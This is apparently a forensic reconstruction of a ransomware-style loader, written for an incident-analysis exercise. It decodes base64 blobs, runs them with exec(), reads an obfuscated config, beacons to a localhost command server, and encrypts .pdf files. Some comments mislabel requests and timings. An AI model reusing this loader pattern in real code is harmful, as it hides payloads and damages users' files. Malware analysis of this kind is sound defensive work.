###############################################################################
# RECONSTRUCTED: sample_loader.py
#
# Inferred from the decoded cache blobs (a.dat, b.dat, session.db),
# incident_engine.log execution timeline, fs_events.log, traffic.log,
# and signal strings embedded in strings_dump.txt.
#
# WARNING: This is MALICIOUS code (file encryptor + C2 beacon).
# Reconstructed for analysis purposes only. DO NOT EXECUTE.
###############################################################################

import base64
import json
import os
import urllib.request

# ---- Step 1: Load encoded blobs from cache/ --------------------------------
with open("cache/a.dat", "r") as f:
    blob_a = base64.b64decode(f.read().strip())       # -> scan_targets code

with open("cache/b.dat", "r") as f:
    blob_b = base64.b64decode(f.read().strip())       # -> transform code

# incident_engine.log [09:00:01] blobs:loaded=a.dat,b.dat

# ---- Step 2: Load config from session.db (reversed base64 JSON) ------------
with open("cache/session.db", "r") as f:
    raw = f.read().strip()
    config = json.loads(base64.b64decode(raw[::-1]).decode("utf-8"))

# config = {
#   "target_exts": [".pdf"],
#   "k": 42,
#   "register": "http://localhost:8000/register",
#   "done": "http://localhost:8000/done?count={count}",
#   "note": "Your files have been processed."
# }

# incident_engine.log [09:00:02] session:loaded

# ---- Step 3: Dynamically load scan and transform via exec() ----------------
ns = {}
exec(blob_a.decode("utf-8"), ns)    # defines scan_targets(root, exts)
exec(blob_b.decode("utf-8"), ns)    # defines transform(data, key)

# ---- Step 4: C2 registration -----------------------------------------------
try:
    urllib.request.urlopen(config["register"])     # POST localhost:8000/register
except Exception:
    pass

# traffic.log [09:00:00] POST http://localhost:8000/register

# ---- Step 5: Scan and encrypt target files ----------------------------------
# incident_engine.log [09:00:03] processing:start

targets = ns["scan_targets"](".", config["target_exts"])

count = 0
for path in targets:
    try:
        with open(path, "rb") as f:
            data = f.read()
        encrypted = ns["transform"](data, config["k"])
        with open(path + ".tmp", "wb") as f:
            f.write(encrypted)
        count += 1
    except Exception:
        pass

# fs_events.log shows WRITE for: report1.pdf.tmp, notes.pdf.tmp,
#   budget.pdf.tmp, slides.pdf.tmp (4 files)
# manual.pdf was NOT encrypted (possibly excluded or skipped)

# ---- Step 6: C2 completion beacon ------------------------------------------
try:
    urllib.request.urlopen(config["done"].format(count=count))
except Exception:
    pass

# traffic.log [09:02:00] POST http://localhost:8000/done?count=4
# incident_engine.log [09:02:00] processing:done count=4
